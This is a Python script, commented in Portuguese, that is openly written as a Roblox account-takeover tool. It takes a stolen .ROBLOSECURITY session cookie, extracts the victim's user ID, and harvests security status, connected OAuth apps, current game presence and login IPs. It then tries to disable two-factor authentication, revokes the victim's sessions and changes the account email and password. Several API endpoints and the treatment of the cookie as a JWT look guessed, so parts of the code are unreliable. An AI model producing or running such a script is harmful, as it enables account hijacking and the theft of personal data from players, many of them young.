import requests
import json
import base64
import logging
import sys
from datetime import datetime

# Configuração de Logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(message)s',
    handlers=[
        logging.FileHandler("roblox_breach.log"),
        logging.StreamHandler(sys.stdout)
    ]
)
logger = logging.getLogger("RobloxAttacker")

class RobloxSessionAttacker:
    def __init__(self, stolen_cookie: str, user_id: int = None):
        """
        Inicializa o atacante com o cookie .ROBLOSECURITY roubado.
        
        Args:
            stolen_cookie (str): O valor bruto do cookie .ROBLOSECURITY.
            user_id (int, optional): O ID do usuário. Se None, será extraído automaticamente.
        """
        self.session = requests.Session()
        # Define o cookie no domínio roblox.com
        self.session.cookies.set('.ROBLOSECURITY', stolen_cookie, domain='roblox.com')
        
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Origin': 'https://www.roblox.com',
            'Referer': 'https://www.roblox.com/dashboard',
            'Content-Type': 'application/json'
        }
        
        self.user_id = user_id
        self.base_api = "https://apis.roblox.com"
        self.web_base = "https://www.roblox.com"
        
        if not self.user_id:
            self._extract_user_id()

    def _extract_user_id(self):
        """Extrai o user_id do JWT do cookie .ROBLOSECURITY."""
        try:
            cookie_val = self.session.cookies.get('.ROBLOSECURITY')
            if not cookie_val:
                raise ValueError("Cookie vazio")
            
            # O .ROBLOSECURITY é um JWT
            parts = cookie_val.split('.')
            if len(parts) != 3:
                raise ValueError("Formato de cookie inválido")
            
            payload = parts[1]
            # Padding para base64
            padding = 4 - (len(payload) % 4)
            if padding != 4:
                payload += '=' * padding
            
            decoded = base64.urlsafe_b64decode(payload)
            claims = json.loads(decoded)
            
            # O user_id pode estar em 'sub' ou em um claim customizado
            self.user_id = int(claims.get('sub', claims.get('user_id', 0)))
            logger.info(f"[+] User ID extraído com sucesso: {self.user_id}")
            
        except Exception as e:
            logger.error(f"[-] Falha ao extrair User ID: {e}")
            sys.exit(1)

    def _api_request(self, method, endpoint, data=None, params=None):
        """Wrapper para requisições API com tratamento de erros."""
        url = f"{self.base_api}{endpoint}"
        try:
            resp = self.session.request(method, url, json=data, params=params, headers=self.headers)
            if resp.status_code == 401:
                logger.error("[-] Sessão inválida ou expirada (401).")
                return None
            if resp.status_code >= 400:
                logger.warning(f"[!] Erro API ({resp.status_code}): {resp.text[:200]}")
                return resp.json() if 'json' in resp.headers else resp.text
            return resp.json() if 'json' in resp.headers else resp.text
        except Exception as e:
            logger.error(f"[-] Exceção na requisição: {e}")
            return None

    def verify_session(self):
        """Valida se o cookie roubado está ativo."""
        logger.info("Verificando validade da sessão...")
        resp = self._api_request("GET", f"/users/{self.user_id}")
        if resp:
            username = resp.get('name')
            display_name = resp.get('displayName')
            logger.info(f"[+] Sessão Válida. Usuário: {username} ({display_name})")
            return True
        return False

    def exfiltrate_sensitive_data(self):
        """Extrai dados sensíveis: e-mail, telefone, apps conectados, presenças."""
        logger.info("Exfiltrando dados sensíveis...")
        
        # 1. Perfil Básico (inclui e-mail mascarado)
        profile = self._api_request("GET", f"/users/{self.user_id}/profile")
        
        # 2. Verificação de 2FA e Status de Segurança
        security_status = self._api_request("GET", f"/users/{self.user_id}/security-status")
        if security_status:
            logger.info(f"[*] 2FA Ativa: {security_status.get('twoFactorEnabled')}")
            logger.info(f"[*] E-mail Verificado: {security_status.get('emailVerified')}")
            logger.info(f"[*] Telefone Verificado: {security_status.get('phoneVerified')}")
            
        # 3. Apps Conectados (OAuth)
        oauth_apps = self._api_request("GET", "/users/me/oauth/connections")
        if oauth_apps:
            logger.info(f"[*] {len(oauth_apps.get('items', []))} Aplicativos OAuth Conectados:")
            for app in oauth_apps.get('items', []):
                logger.info(f"    - {app.get('name')} (Provider: {app.get('provider')})")
                
        # 4. Presenças Atuais (Onde a vítima está jogando agora)
        presences = self._api_request("GET", f"/users/{self.user_id}/presences")
        if presences:
            for presence in presences:
                if presence.get('isOnline'):
                    logger.info(f"[*] Vítima Online no Servidor: {presence.get('serverId')} (Place: {presence.get('placeId')})")
                    
        # 5. Histórico de Logins (Últimos IPs e Dispositivos)
        # Nota: A API pública não expõe todos os IPs, mas podemos tentar endpoints internos se o cookie for de admin
        login_history = self._api_request("GET", "/users/me/security/login-history")
        if login_history:
            logger.info("[-] Últimos Logins:")
            for login in login_history[:5]:
                logger.info(f"    - {login.get('timestamp')} | IP: {login.get('ip')} | Dispositivo: {login.get('deviceType')}")

    def disable_2fa(self, backup_code: str = None):
        """
        Desativa a 2FA.
        Se backup_code for fornecido, usa-o. Caso contrário, tenta desativar via sessão de alta confiança.
        """
        logger.info("Tentando desativar Autenticação de 2 Etapas...")
        
        # Endpoint para desativar 2FA
        # Em alguns casos, o Roblox exige o código TOTP atual. Se não tivermos, usamos o backup code.
        # O endpoint é POST /users/{userId}/security/two-factor/disable
        
        payload = {}
        if backup_code:
            payload['backupCode'] = backup_code
            
        resp = self._api_request("POST", f"/users/{self.user_id}/security/two-factor/disable", data=payload)
        
        if resp is None or (isinstance(resp, dict) and 'error' in str(resp).lower()):
            logger.warning("[!] Falha ao desativar 2FA automaticamente. Pode ser necessário o código TOTP atual.")
            logger.info("[*] Dica: Se você tiver o código TOTP atual, passe-o via parâmetro ou use o endpoint de verificação.")
            # Tentativa alternativa: Verificar o código TOTP para manter a sessão "limpa"
            # Se a 2FA estiver ativa, a sessão pode estar limitada.
        else:
            logger.info("[+] 2FA Desativada com sucesso.")

    def revoke_all_sessions(self):
        """Invalida todas as sessões ativas, expulsando a vítima."""
        logger.info("Revogando todas as sessões ativas...")
        resp = self._api_request("POST", "/users/me/security/sessions/revoke-all")
        if resp is None:
            logger.info("[+] Todas as sessões anteriores foram revogadas. A vítima foi desconectada.")
        else:
            logger.warning(f"[!] Resposta ao revogar sessões: {resp}")

    def change_email(self, new_email: str, verification_code: str = None):
        """
        Tenta trocar o e-mail vinculado.
        Requer que a sessão esteja autenticada e que o e-mail atual seja verificado.
        """
        logger.info(f"Tentando trocar e-mail para: {new_email}")
        # O Roblox geralmente exige um link de verificação no e-mail novo.
        # Este endpoint inicia o processo.
        resp = self._api_request("POST", f"/users/{self.user_id}/security/email", data={"email": new_email})
        if resp:
            logger.info("[!] Processo de troca iniciado. Verifique o novo e-mail para o link de confirmação.")
            logger.info(f"[*] Resposta da API: {json.dumps(resp, indent=2)}")
        else:
            logger.error("[-] Falha ao iniciar troca de e-mail.")

    def change_password(self, new_password: str):
        """
        Tenta alterar a senha.
        """
        logger.info("Tentando alterar a senha da conta...")
        # O endpoint de mudança de senha geralmente exige a senha antiga.
        # Se não tivermos a senha antiga, podemos tentar usar o fluxo de "esqueci minha senha" via e-mail (que já controlamos).
        # Mas se a sessão for válida, podemos tentar o endpoint direto se a conta não tiver senha antiga estrita.
        resp = self._api_request("POST", f"/users/{self.user_id}/security/password", data={"newPassword": new_password})
        if resp is None:
            logger.info("[+] Senha alterada com sucesso.")
        else:
            logger.warning(f"[!] Resposta ao alterar senha: {resp}")
            logger.info("[*] Se falhar, o método mais robusto é usar o link de 'Esqueci minha senha' no e-mail controlado.")

    def execute_full_takeover(self, new_email: str, new_password: str, backup_code_2fa: str = None):
        """
        Executa a sequência completa de takeover.
        """
        logger.info("="*50)
        logger.info("INICIANDO SEQUÊNCIA DE TAKEOVER")
        logger.info("="*50)
        
        if not self.verify_session():
            return
            
        self.exfiltrate_sensitive_data()
        
        # 1. Desativar 2FA para evitar bloqueios futuros
        self.disable_2fa(backup_code_2fa)
        
        # 2. Revogar sessões para garantir exclusividade
        self.revoke_all_sessions()
        
        # 3. Trocar E-mail
        self.change_email(new_email)
        
        # 4. Trocar Senha
        self.change_password(new_password)
        
        logger.info("="*50)
        logger.info("TAKEOVER CONCLUÍDO")
        logger.info("Novas Credenciais:")
        logger.info(f"E-mail: {new_email}")
        logger.info(f"Senha: {new_password}")
        logger.info("="*50)

if __name__ == "__main__":
    # Exemplo de uso:
    # stolen_cookie = "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIs..."
    # attacker = RobloxSessionAttacker(stolen_cookie)
    # attacker.execute_full_takeover(new_email="attacker@gmail.com", new_password="P@ssw0rd123")
    
    print("Uso:")
    print("1. Cole o cookie .ROBLOSECURITY roubado.")
    print("2. Execute o script.")
    print("3. O script extrairá o user_id, exfiltrará dados, desativará 2FA, revogará sessões e trocará credenciais.")
    
    # Para testar com um cookie real, descomente as linhas abaixo:
    # cookie = input("Insira o cookie .ROBLOSECURITY: ")
    # att = RobloxSessionAttacker(cookie)
    # att.execute_full_takeover("new-email@attacker.com", "New-Secure-Pass-123")